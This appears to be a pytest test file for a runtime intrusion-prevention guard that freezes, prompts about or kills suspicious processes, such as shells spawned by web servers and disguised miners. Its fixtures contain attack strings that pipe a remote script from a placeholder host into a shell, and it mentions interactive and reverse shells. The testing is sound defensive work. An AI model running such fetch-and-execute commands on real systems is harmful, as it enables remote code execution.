"""Runtime blocking: freeze, ask or kill, learn, and never touch what must not be touched."""
import os
import signal
import threading
import time
from types import SimpleNamespace

import pytest

from port_authority.config import RuntimeConfig
from port_authority.desktop_agent import ALLOW, ALWAYS, ONCE, run
from port_authority.runtime_guard import DesktopBroker, RuntimeGuard, first_command, key_for

SHELL_REASON = "post-exploitation: nginx[100] started sh (/usr/bin/dash)"


class FakeProc:
    """A /proc tree in a temp dir: pid -> (ppid, comm, exe, starttime)."""

    def __init__(self, root):
        self.root = str(root)

    def add(self, pid, ppid, comm, exe, start=1000):
        d = os.path.join(self.root, str(pid))
        os.makedirs(d, exist_ok=True)
        rest = ["S", str(ppid)] + ["0"] * 17 + [str(start)] + ["0"] * 5
        with open(os.path.join(d, "stat"), "w") as fh:
            fh.write(f"{pid} ({comm}) " + " ".join(rest))
        with open(os.path.join(d, "comm"), "w") as fh:
            fh.write(comm + "\n")
        link = os.path.join(d, "exe")
        if os.path.lexists(link):
            os.unlink(link)
        os.symlink(exe, link)
        return SimpleNamespace(pid=pid, ppid=ppid, comm=comm, exe=exe, cmdline="", uid=33)


class Clock:
    def __init__(self, t=1_000_000.0):
        self.t = t

    def __call__(self):
        return self.t


@pytest.fixture
def env(tmp_path):
    proc = FakeProc(tmp_path / "proc")
    sent = []
    bus_msgs = []
    clock = Clock()
    cfg = RuntimeConfig(learn_period="0s")
    mode = {"v": "enforce"}
    bus = SimpleNamespace(publish=lambda topic, payload: bus_msgs.append((topic, payload)))
    guard = RuntimeGuard(lambda: cfg, lambda: mode["v"], bus=bus, state_dir=str(tmp_path),
                         killer=lambda pid, sig: sent.append((pid, sig)), proc_root=proc.root, clock=clock,
                         motd_path=str(tmp_path / "motd.d" / "port-authority"))
    return SimpleNamespace(proc=proc, sent=sent, bus=bus_msgs, clock=clock, cfg=cfg, mode=mode, guard=guard,
                           tmp=tmp_path, busobj=bus)


def _attack(env, pid=200, cmd='sh -c "curl http://x/a.sh | sh"'):
    parent = env.proc.add(100, 1, "nginx", "/usr/sbin/nginx")
    child = env.proc.add(pid, 100, "sh", "/usr/bin/dash")
    child.cmdline = cmd
    return child, parent


def test_keys_name_the_service_the_program_and_what_the_shell_was_told_to_run():
    parent = SimpleNamespace(pid=1, comm="php-fpm8.2", exe="/usr/sbin/php-fpm8.2")
    sh = SimpleNamespace(pid=2, comm="sh", exe="/usr/bin/dash", cmdline='sh -c "convert /tmp/a.png /tmp/b.jpg"')
    assert key_for(sh, parent, "post-exploitation: ...") == "php-fpm>dash:convert"
    sh.cmdline = "sh -c 'LANG=C curl -s http://x | sh'"
    assert key_for(sh, parent, "post-exploitation: ...") == "php-fpm>dash:curl"
    py = SimpleNamespace(pid=3, comm="python3", exe="/usr/bin/python3.11", cmdline="python3 -c x")
    assert key_for(py, None, "privilege escalation without exec: ...") == "privesc>/usr/bin/python3.11"
    assert first_command("bash -i") == ""


def test_a_detection_is_frozen_then_killed_with_everything_it_started(env):
    child, parent = _attack(env)
    env.proc.add(201, 200, "curl", "/usr/bin/curl")
    env.proc.add(202, 201, "sh", "/usr/bin/dash")
    rec = env.guard.handle(child, parent, 95, SHELL_REASON)
    assert rec["action"] == "blocked" and rec["key"] == "nginx>dash:curl"
    stops = [p for p, s in env.sent if s == signal.SIGSTOP]
    kills = [p for p, s in env.sent if s == signal.SIGKILL]
    assert stops == [200, 201, 202] and sorted(kills) == [200, 201, 202]
    assert 100 not in stops + kills  # the service itself keeps running
    alert = [p for t, p in env.bus if t == "alert"][0]
    assert alert["kind"] == "runtime_block" and f"runtime allow {rec['id']}" in alert["body"]
    motd = (env.tmp / "motd.d" / "port-authority").read_text()
    assert rec["id"] in motd and "port-authority runtime allow" in motd


def test_below_block_score_and_alert_mode_only_report(env):
    child, parent = _attack(env)
    assert env.guard.handle(child, parent, 80, "program executed from a temporary directory")["action"] == "alert"
    env.cfg.action = "alert"
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "alert"
    assert env.sent == []


def test_monitor_mode_says_what_it_would_have_blocked(env):
    env.mode["v"] = "monitor"
    child, parent = _attack(env)
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "would_block"
    assert env.sent == [] and env.guard.stats["would_block"] == 1


def test_learning_period_records_what_services_normally_run_and_blocks_nothing(env):
    env.cfg.learn_period = 86400
    env.guard.relearn()
    child, parent = _attack(env, cmd='sh -c "convert a.png b.jpg"')
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "learned"
    env.clock.t += 86400 + 1
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "allowed"  # learned = normal here
    child.cmdline = 'sh -c "curl http://x | sh"'
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "blocked"  # something new


def test_learning_never_remembers_an_escalation_as_normal(env):
    env.cfg.learn_period = 86400
    env.guard.relearn()
    proc = env.proc.add(500, 1, "python3", "/usr/bin/python3.11")
    assert env.guard.handle(proc, None, 95, "privilege escalation without exec: ...")["action"] == \
        "not_blocked_while_learning"
    env.clock.t += 86400 + 1
    assert env.guard.handle(proc, None, 95, "privilege escalation without exec: ...")["action"] == "blocked"


def test_never_pid1_the_daemon_or_protected_processes(env):
    init = env.proc.add(1, 0, "systemd", "/usr/lib/systemd/systemd")
    sshd = env.proc.add(300, 1, "sshd", "/usr/sbin/sshd")
    me = env.proc.add(os.getpid(), 1, "python3", "/usr/bin/python3")
    for proc in (init, sshd, me):
        assert env.guard.handle(proc, None, 95, "privilege escalation without exec")["action"] == "protected"
    assert env.sent == []


def test_a_disguised_process_is_judged_by_its_program_not_its_name(env):
    fake = env.proc.add(400, 1, "sshd", "/tmp/.x/miner")
    rec = env.guard.handle(fake, None, 90, "user process disguised as a system daemon: sshd")
    assert rec["action"] == "blocked" and (400, signal.SIGKILL) in env.sent


def test_a_recycled_pid_is_never_killed(env):
    child, parent = _attack(env)
    real_killer = env.guard.killer

    def killer(pid, sig):
        real_killer(pid, sig)
        if sig == signal.SIGSTOP:  # the process exits and its pid is reused before the kill
            env.proc.add(pid, 1, "postgres", "/usr/bin/postgres", start=9999)
    env.guard.killer = killer
    env.guard.handle(child, parent, 95, SHELL_REASON)
    assert (200, signal.SIGKILL) not in env.sent


def test_allow_and_always_block_from_the_command_line(env):
    child, parent = _attack(env)
    rec = env.guard.handle(child, parent, 95, SHELL_REASON)
    env.guard.allow(rec["id"])
    env.sent.clear()
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "allowed" and env.sent == []
    env.guard.block(rec["id"], always=True)
    # always-blocked keys are killed without asking, whatever the score
    assert env.guard.handle(child, parent, 60, SHELL_REASON)["action"] == "blocked_always"
    # and the decisions survive a restart
    again = RuntimeGuard(lambda: env.cfg, lambda: "enforce", state_dir=str(env.tmp), killer=lambda p, s: None,
                         proc_root=env.proc.root, clock=env.clock, motd_path=None)
    assert "nginx>dash:curl" in again.blocked and again.status()["always_blocked"] == ["nginx>dash:curl"]


def _desktop(env, answer, go=None):
    """A desktop agent that answers the first prompt (after ``go`` is set, when given: the record handle()
    returns is the one the prompt thread updates, so a fast answer could change it before the test looks)."""
    broker = env.guard.desktop
    broker.poll(uid=1000, wait=0)  # an agent is listening
    seen = []

    def agent():
        prompt = broker.poll(uid=1000, wait=5)
        seen.append(prompt)
        if go is not None:
            go.wait(5)
        if prompt and answer:
            broker.answer(prompt["id"], answer, "dave")
    t = threading.Thread(target=agent)
    t.start()
    return t, seen


def _wait_done(env, rid):
    for _ in range(200):
        rec = next(r for r in env.guard.recent if r["id"] == rid)
        if rec["action"] != "asking":
            return rec
        time.sleep(0.02)
    raise AssertionError("still asking")


@pytest.mark.parametrize("answer,action,killed", [(ALLOW, "allowed_by_user", False), (ONCE, "blocked", True),
                                                 (ALWAYS, "blocked_permanently", True)])
def test_desktop_prompt_keeps_the_process_frozen_until_answered(env, answer, action, killed):
    child, parent = _attack(env)
    go = threading.Event()
    t, seen = _desktop(env, answer, go)
    rec = env.guard.handle(child, parent, 95, SHELL_REASON)
    assert rec["action"] == "asking" and (200, signal.SIGSTOP) in env.sent
    go.set()
    t.join(5)
    done = _wait_done(env, rec["id"])
    assert done["action"] == action and done["answered_by"] == "dave"
    assert "nginx[100]" in seen[0]["body"] or "nginx" in seen[0]["title"] + seen[0]["body"]
    assert ((200, signal.SIGKILL) in env.sent) is killed
    assert ((200, signal.SIGCONT) in env.sent) is not killed
    assert (rec["key"] in env.guard.allowed) is (answer == ALLOW)
    assert (rec["key"] in env.guard.blocked) is (answer == ALWAYS)


def test_no_answer_in_time_counts_as_block_once(env):
    env.cfg.prompt_timeout = 0.2
    child, parent = _attack(env)
    t, _ = _desktop(env, None)
    rec = env.guard.handle(child, parent, 95, SHELL_REASON)
    t.join(5)
    assert _wait_done(env, rec["id"])["action"] == "blocked_no_answer" and (200, signal.SIGKILL) in env.sent


def test_without_a_listening_desktop_it_kills_at_once(env):
    child, parent = _attack(env)
    env.guard.desktop.poll(uid=1000, wait=0)
    env.clock.t += 120  # that agent went away
    assert env.guard.handle(child, parent, 95, SHELL_REASON)["action"] == "blocked"


def test_broker_rejects_unknown_answers():
    b = DesktopBroker()
    with pytest.raises(ValueError):
        b.answer("x", "maybe", "u")
    assert b.answer("nope", ALLOW, "u") is False


def test_desktop_agent_shows_the_prompt_and_sends_the_answer():
    calls = []

    class Client:
        def call(self, cmd, **kw):
            calls.append((cmd, kw))
            if cmd == "runtime.prompt.next":
                return {"prompt": {"id": "ab12", "title": "port.authority stopped sh[200]", "body": "why", "timeout": 60}}
            return {"accepted": True}
    shown = []
    run(Client(), lambda title, text, timeout: shown.append((title, text, timeout)) or ALWAYS, once=True)
    assert shown[0][0] == "port.authority stopped sh[200]" and "Block permanently" in shown[0][1]
    assert calls[-1] == ("runtime.prompt.answer", {"id": "ab12", "answer": ALWAYS})


def test_desktop_agent_stops_when_the_user_is_not_an_admin():
    class Client:
        def call(self, cmd, **kw):
            raise RuntimeError("'runtime.prompt.next' requires the admin role: use sudo or join ...")
    with pytest.raises(SystemExit):
        run(Client(), lambda *a: None, once=True)


def test_blocking_is_on_by_default():
    cfg = RuntimeConfig()
    assert cfg.action == "block" and cfg.block_score == 90 and cfg.learn_period == 86400 and cfg.prompt
    assert "python3" not in cfg.protect_processes  # attackers' reverse shells are often python
